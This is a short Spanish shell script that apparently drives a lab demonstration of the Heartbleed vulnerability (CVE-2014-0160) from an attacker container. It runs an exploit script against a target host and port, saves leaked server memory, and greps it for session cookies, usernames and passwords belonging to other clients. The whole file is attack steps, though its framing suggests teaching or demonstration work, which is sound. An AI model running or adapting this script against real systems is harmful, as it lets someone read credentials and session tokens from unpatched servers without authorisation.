#!/bin/sh
# Demo de ataque Heartbleed de principio a fin, todo desde el contenedor atacante.
set -e
TARGET="${1:-servidor}"
PORT="${2:-443}"

echo "=================================================="
echo "  DEMO HEARTBLEED (CVE-2014-0160)  ->  $TARGET:$PORT"
echo "=================================================="

echo
echo "-- PASO 1 - Confirmar que el servidor responde al latido malicioso"
python3 /opt/heartbleed.py "$TARGET" -p "$PORT" -n 3

echo
echo "-- PASO 2 - Robar memoria y buscar secretos de otros clientes --"
echo "  (el contenedor 'cliente' esta metiendo cookies y credenciales en bucle)"
python3 /opt/heartbleed.py "$TARGET" -p "$PORT" -n 15

echo
echo "-- PASO 3 - Secretos filtrados SIN autenticarnos --"
if strings /tmp/leak.bin | grep -iE 'SESSIONID|TestSSI|password=|username=' ; then
    echo
    echo "[+] Eso son cookies/credenciales de clientes, leidas de la"
    echo "    memoria del servidor solo con Heartbleed."
else
    echo "[-] No aparecieron secretos esta vez. Lanza de nuevo: ./attack.sh"
    echo "    (cada latido trae un trozo distinto de memoria; a veces hay que repetir)"
fi

echo
echo "-- Para ver la memoria cruda filtrada --"
echo "   python3 /opt/heartbleed.py $TARGET -n 5 --raw"
